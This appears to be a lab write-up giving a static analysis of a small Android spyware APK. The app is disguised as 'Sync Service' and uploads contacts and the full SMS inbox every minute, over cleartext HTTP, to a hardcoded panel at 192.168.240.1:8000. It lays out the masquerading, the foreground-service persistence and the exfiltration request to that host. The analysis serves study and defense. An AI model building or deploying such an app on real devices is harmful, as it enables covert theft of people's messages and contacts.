# What your APK actually is — a full read

A static read of `com.lab.ctrl` as it exists in this repo right now, in the order an
analyst (or an attacker) would work through it:

**manifest → permissions → entry point → service → receiver → the gaps.**

Everything below cites real lines in this repository.

---

## 0. Identity card

| Field | Value | Where |
|---|---|---|
| Package / applicationId | `com.lab.ctrl` | `app/build.gradle:11` |
| Launcher label | **"Sync Service"** | `AndroidManifest.xml:10` |
| Icon | none declared → generic system icon | `AndroidManifest.xml:9-12` |
| versionName / Code | 1.0 / 1 | `app/build.gradle:14-15` |
| minSdk / targetSdk / compileSdk | 24 / **30** / 34 | `app/build.gradle:12-13,8` |
| Build type shipped | **debug** (`minifyEnabled false`) | `app/build.gradle:19-20` |
| Artifact | `app/build/outputs/apk/debug/app-debug.apk` | `build.yml` |
| Components | 1 Activity (exported), 1 Service (not exported) | `AndroidManifest.xml:14-26` |

Two things already stand out before you read a line of Kotlin:

1. The APK is named **"Sync Service"**, has **no custom icon**, and shows the generic
   Android artwork on the launcher. That is not a bug — it is the canonical
   *brand-mimicry* trick: a name that sounds like an OS component sitting next to
   Settings and Play Services. It is also the first thing an investigator notices,
   because a "system" app that appears in `pm list packages -3` (third-party list)
   is a contradiction.
2. It is a **debug build**. `debuggable="true"` is injected by the Android Gradle
   Plugin, and `minifyEnabled false` means no R8 renaming. The consequence is that
   `jadx` recovers this source almost verbatim, and `adb shell run-as com.lab.ctrl`
   works on any device that allows ADB — so the APK's own private storage (caches,
   prefs, any staged files) is readable by whoever holds the cable.

---

## 1. Permissions — what the app asks the OS for

`AndroidManifest.xml:4-7`

| Permission | Protection level | Why it's there |
|---|---|---|
| `INTERNET` | normal, granted at install | reach `192.168.240.1:8000` |
| `READ_CONTACTS` | **dangerous** | `ExfilService.uploadContacts()` |
| `READ_SMS` | **dangerous, hard-restricted** | `ExfilService.uploadSms()` |
| `FOREGROUND_SERVICE` | normal | keep the poller alive (`ExfilService:48`) |

At runtime it additionally asks for `POST_NOTIFICATIONS` on API 33+
(`MainActivity.kt:43`) — **but never declares it in the manifest**. On Android 13
that permission request is auto-denied. It does not break the lab (on API 33 the
notification permission is only enforced for the *drawer visibility* of apps
targeting 33+; your `targetSdk 30` means the notification still posts), but if you
ever raise `targetSdk` this line becomes dead code. Note this now, because it is
exactly the kind of silent breakage that wastes an hour in a lab.

**What is *not* requested** — this is the honest answer to "what can it steal today":

- no `READ_MEDIA_IMAGES` / `READ_EXTERNAL_STORAGE` → **no photos, no screenshots,
  no WhatsApp images, no camera roll at all**
- no `CAMERA`, no `RECORD_AUDIO` → no live capture
- no `ACCESS_FINE_LOCATION` → no GPS
- no `READ_CALL_LOG`, no `READ_PHONE_STATE` → no call history, no IMEI
- no `QUERY_ALL_PACKAGES` → no installed-app inventory
- no `WRITE_EXTERNAL_STORAGE`, no `MANAGE_EXTERNAL_STORAGE` → cannot write files out

So: **contacts + SMS inbox. That is the entire collection surface.** Photo
collection does not exist in this APK yet — see `03-adding-photos.md` for what it
would take and what it unlocks.

---

## 2. Entry point — `MainActivity.kt`

```
onCreate  →  three-View LinearLayout, one button  (lines 21-37)
               └── "Grant permissions & start"
onClick   →  requestPermissions(needed(), 1)       (line 34)
result    →  filter granted, print them in grey text (lines 48-53)
               └── if READ_CONTACTS granted → startForegroundService  (lines 54-57)
```

Notes a reviewer would flag:

- **`android:exported="true"` with a `MAIN`/`LAUNCHER` filter** (`AndroidManifest.xml:16-20`).
  Exported is normal for a launcher activity, but it also means *any other app on the
  device* can `startActivity()` into it. Harmless here (it only shows a button), but
  it is the kind of component that becomes a problem the moment it accepts extras.
- **The gate is contacts-only.** `granted.contains("READ_CONTACTS")` starts the
  service, and the service then reads SMS *regardless*. If the user grants contacts
  and denies SMS, the app runs with whatever it can get and fails silently — see
  the exception swallowing in §3. A defender would call this "permission-set
  downgrade tolerance": it degrades but does not stop.
- No `setContentView` theme sanity, no permission rationale screen, no
  `shouldShowRequestPermissionRationale`. For a lure app this is fine; for a lab it
  means you cannot demonstrate a *second* denial path.

---

## 3. The engine — `ExfilService.kt`

### Lifecycle

```
onStartCommand                                   (line 38)
 ├─ create channel "lab", name "Sync", IMPORTANCE_LOW   (39-42)
 ├─ Notification: "Syncing data" + stat_sys_download icon  (44-47)
 ├─ startForeground(1, notification)             (48)   ← cannot be killed quietly
 ├─ first run only: handler.post(poller)         (50)
 └─ return START_STICKY                          (51)   ← restart after kill

poller (31-36):  Thread { sync() }  →  handler.postDelayed(this, 60_000)
```

So the actual beacon is a **60-second loop that re-reads and re-uploads the whole
dataset every cycle**, not a delta sync. Two consequences you should be able to
name in a lab report:

- The panel receives the **entire** contact list and **entire** SMS inbox every
  minute. `panel.py:85` does `STORE[key] = payload` — it *overwrites*, so the panel
  reflects "latest snapshot", not a history. If a message is deleted on the phone,
  it also disappears from the panel. That is a data-fidelity limitation worth
  showing.
- `START_STICKY` + foreground notification is the app's persistence story. It is
  resilient to task-swiping, and it is **loud**: the notification is permanent and
  cannot be dismissed while the service runs. This is the exact trade every
  real-world Android spyware kit has to make, and the forced notification (API 26+)
  is why they moved to `AccessibilityService` abuse and alarm-based wakeups instead.

### Exfiltrated fields

`uploadContacts()` — `ContactsContract.CommonDataKinds.Phone.CONTENT_URI`
(lines 61-67), columns `DISPLAY_NAME`, `NUMBER`:

```json
[{"name":"Test Person","phone":"+911234567890"}]
```

A multi-number contact appears **once per number** (Phone table is per-number, no
`GROUP BY`), so the panel dedupes nothing. No email, no postal address, no
`PHOTO_URI`, no `CONTACT_ID`, no last-contacted timestamp.

`uploadSms()` — `content://sms/inbox`, columns `address`, `body`, `date`,
ordered `date DESC` (lines 80-92), **unbounded** — the whole inbox:

```json
[{"address":"+919999999999","body":"lab test message one","date":"1730000000000"}]
```

Inbox only. Not sent, not drafts, not outbox, not MMS (which would need
`content://mms` + `mms/part`), no attachments, no SIM slot, no read/unread flag.
`date` stays a string — the panel converts it client-side (`panel.py:53`).

### Transport — `post()` (95-106)

```
POST http://192.168.240.1:8000/api/{contacts,sms}
Content-Type: application/json
body: raw JSON array, no compression, no encryption, no auth header,
      no device identifier, no timestamp
connectTimeout 8000 / readTimeout 8000, then disconnect()
```

This is where the lab gets its most useful material:

- **Cleartext HTTP** (`usesCleartextTraffic="true"`, manifest line 11, and there is
  no `network_security_config.xml`). The full contact list and every SMS body cross
  the bridge as plaintext. Any process that can see `waydroid0` — `tcpdump`, mitmproxy,
  even `curl` on a shared Wi-Fi — reconstructs the loot with zero effort. **The spy's
  own traffic is the defender's best evidence.**
- **No authentication, no device ID.** Any host that can route to `:8000` can
  `POST` fabricated data, and `GET /api/data` (`panel.py:67-70`) hands the whole
  dataset to *anyone* — the collection server is an unauthenticated open database.
  This mirrors the single most common real-world failure of these kits: the panel
  ends up internet-facing and gets indexed by mass scanners.
- **Hardcoded `BASE`** (line 26) is simultaneously the strongest indicator of
  compromise and the easiest thing to sinkhole. It is also why the app is fragile:
  no host fallback, no TLS pinning, and no config file.
- **`try { } catch (_: Exception) {}`** (55-56) — every failure (no network, no
  permission, panel down, JSON error) is invisible. No log line, no retry backoff,
  no panel-side error. In the lab this looks like "the panel is empty and nothing
  tells me why", which is why `README.md` has a four-step troubleshooting ladder.

---

## 4. Receiver — `panel.py`

- `STORE` in memory, mirrored to `lab_data.json` (`18`, `87`).
- `HOST, PORT = "127.0.0.1", 8000` (line 19). The README tells you to rewrite this to
  `0.0.0.0` for Waydroid — and that is correct, but be explicit in your write-up that
  you just **turned an authenticated-nothing server into a LAN-wide one**. `0.0.0.0`
  on a café Wi-Fi means every laptop on the network can read `GET /api/data`.
- `do_GET` serves the dashboard for *any* path that is not `/api/data` (line 70) —
  no 404s, no method checks beyond GET/POST.
- `do_POST` accepts only two paths (80-84) and has **no size limit**: `Content-Length`
  is trusted (`73`). A one-line `curl` with a 2 GB body is a memory exhaustion DoS on
  your own lab box. Trivial to fix, worth fixing.
- Dashboard renders with `esc()` (line 52) — XSS is handled. Good habit; note that a
  *malicious* SMS body is attacker-controlled input reaching a browser, which is why
  that escaping matters here more than it looks.

---

## 5. Build & delivery chain

`.github/workflows/build.yml`: checkout → JDK 17 → preinstalled Android SDK →
Gradle 8.5 → `assembleDebug` → upload `lab-apk.zip`. Pinned to AGP 8.1.4 /
Kotlin 1.9.22 (`build.gradle:3-4`), `compileSdk 34`.

The important property is not the pipeline, it is that **the APK is built from
public source and handed to you as an artifact you sideload**. That is precisely how
a trojanised build reaches a victim: not through the Play Store, but as a file in a
chat, a "free photo editor" APK, or an update link. Your lab reproduces the delivery
vector (sideload + permission grant + cleartext C2) without needing to write a
loader.

Two build landmines to know about:

- `compileSdk 34` + `targetSdk 30`: on an Android 14 device your app is exempt from
  the `foregroundServiceType` requirement. Raise `targetSdk` to 34 and
  `startForeground(1, n)` (`ExfilService:48`) throws
  `MissingForegroundServiceTypeException` at runtime. Your "upgrade" silently kills
  the lab.
- `POST_NOTIFICATIONS` is requested but not declared (see §1). Declare it or stop
  asking for it.

---

## 6. One-page data-flow map

```
  ┌──────────────── com.lab.ctrl (device you own) ───────────────┐
  │                                                              │
  │  MainActivity ──button──► requestPermissions ──grant──┐      │
  │   (exported, "Sync Service")                          │      │
  │                                                       ▼      │
  │  ExfilService (foreground, START_STICKY, 60 s loop)          │
  │     │                                                        │
  │     ├── ContactsContract Phone  ──► name, phone               │
  │     └── content://sms/inbox     ──► address, body, date       │
  │                                                              │
  │  post() ── HTTP/1.1 cleartext, no auth ──┐                    │
  └──────────────────────────────────────────┼───────────────────┘
                                             ▼
                        http://192.168.240.1:8000
                        panel.py  (no auth, no size cap)
                          /api/contacts  ─► STORE["contacts"]
                          /api/sms       ─► STORE["sms"]
                          /api/data (GET)─► everyone
                          lab_data.json  ─► disk, plaintext
```

---

## 7. Verdict

A **minimal, honest, working SMS+contacts exfiltration client**, built the way a
low-effort real-world sample is built:

| Trait | Present? | Real-world analogue |
|---|---|---|
| Innocuous "system-sounding" label, generic icon | ✅ | brand mimicry / masquerading |
| Hard-restricted permissions requested at once | ✅ | permission-maximising lure |
| Foreground service + `START_STICKY` | ✅ | persistence |
| Fixed 60 s beacon | ✅ | C2 check-in |
| Cleartext HTTP to a hardcoded IP | ✅ | cheap infra, no operational security |
| No auth on either side | ✅ | open collection panel |
| No obfuscation, debug build | ✅ | casual / commodity-grade |
| Photos, camera, location, call log, files | ❌ | absent — the app is narrower than its name implies |

That last row is the key finding for your lab: **the name "Sync Service" and the
`READ_SMS` grant promise far more than the code delivers.** Volume comes from SMS
bodies and the contact graph, not from media.

Next: `02-what-attackers-do-with-it.md`.
